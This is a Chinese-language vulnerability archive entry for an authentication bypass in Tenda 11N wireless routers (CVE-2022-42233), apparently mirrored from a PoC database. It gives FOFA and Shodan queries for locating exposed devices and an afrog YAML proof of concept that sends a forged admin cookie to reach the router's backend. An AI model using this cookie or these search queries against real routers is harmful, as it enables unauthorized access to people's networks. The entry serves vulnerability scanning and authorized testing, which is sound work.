---
title: 'tenda-11n-cookie-unauth-access: Tenda 11N无线路由器 Cookie 越权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: tenda
product: Tenda 11N
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tenda-11n-cookie-unauth-access.yaml
biupoc_url: https://poc.biu.life/ti/yqWeY7Px1qmyj4S8rtnFyPFuVflaSIsn8YwVvjilQSBc1FnjEEmF-Q9szrlLZ6hK8BVrcQey1D3qiU-P2QuS-0L5bJ26vGLZG5XI5_jQ5hPuyEtV6u4Y77YHJydXeuRL7E4Z6NEs8cI
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Tenda-11N%E6%97%A0%E7%BA%BF%E8%B7%AF%E7%94%B1%E5%99%A8-Cookie-%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1653.html
- https://www.hackjie.com/docs/3257.html
- https://cn-sec.com/archives/2152532.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/vulnerability-wiki/
- https://www.ddosi.org/afrog/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-42233.yaml
---

# tenda-11n-cookie-unauth-access: Tenda 11N无线路由器 Cookie 越权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yqWeY7Px1qmyj4S8rtnFyPFuVflaSIsn8YwVvjilQSBc1FnjEEmF-Q9szrlLZ6hK8BVrcQey1D3qiU-P2QuS-0L5bJ26vGLZG5XI5_jQ5hPuyEtV6u4Y77YHJydXeuRL7E4Z6NEs8cI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tenda 11N
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tenda 11N无线路由器由于只验证Cookie，导致任意用户伪造Cookie即可进入后台FOFA: app="TENDA-11N无线路由器"FOFA: product=="Tenda-11N-Wireless-AP"SHODAN: http.title:"Tenda 11N"

## PoC

```yaml
id: tenda-11n-cookie-unauth-access

info:
  name: Tenda 11N无线路由器 Cookie 越权访问漏洞
  author: zan8in
  severity: high
  description: |
    Tenda 11N无线路由器由于只验证Cookie，导致任意用户伪造Cookie即可进入后台
    FOFA: app="TENDA-11N无线路由器"
    FOFA: product=="Tenda-11N-Wireless-AP"
    SHODAN: http.title:"Tenda 11N"
  reference:
    - https://github.com/D0ngsec/vulns/blob/main/Tenda/Tenda_11N_Authentication_Bypass.md
    - https://nvd.nist.gov/vuln/detail/CVE-2022-42233
  tags: cve,cve2022,tenda,auth-bypass,router,iot
  created: 2023/06/16

rules:
  r0:
    request:
      method: GET
      path: /index.asp
      headers:
        Cookie: admin:language=cn
    expression: response.status == 200 && response.body.bcontains(b'<title>TENDA') && response.body.bcontains(b'def_PUN') && response.body.bcontains(b'def_PPW') && response.body.bcontains(b'def_WANT')
expression: r0()
```

独立文件：[`pocs/2025/2025_tenda-11n-cookie-unauth-access-tenda-11n无线路由器-cookie-越权访问漏洞.yaml`](../../pocs/2025/2025_tenda-11n-cookie-unauth-access-tenda-11n无线路由器-cookie-越权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tenda-11n-cookie-unauth-access.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Tenda-11N%E6%97%A0%E7%BA%BF%E8%B7%AF%E7%94%B1%E5%99%A8-Cookie-%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1653.html
- https://www.hackjie.com/docs/3257.html
- https://cn-sec.com/archives/2152532.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/vulnerability-wiki/
- https://www.ddosi.org/afrog/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-42233.yaml
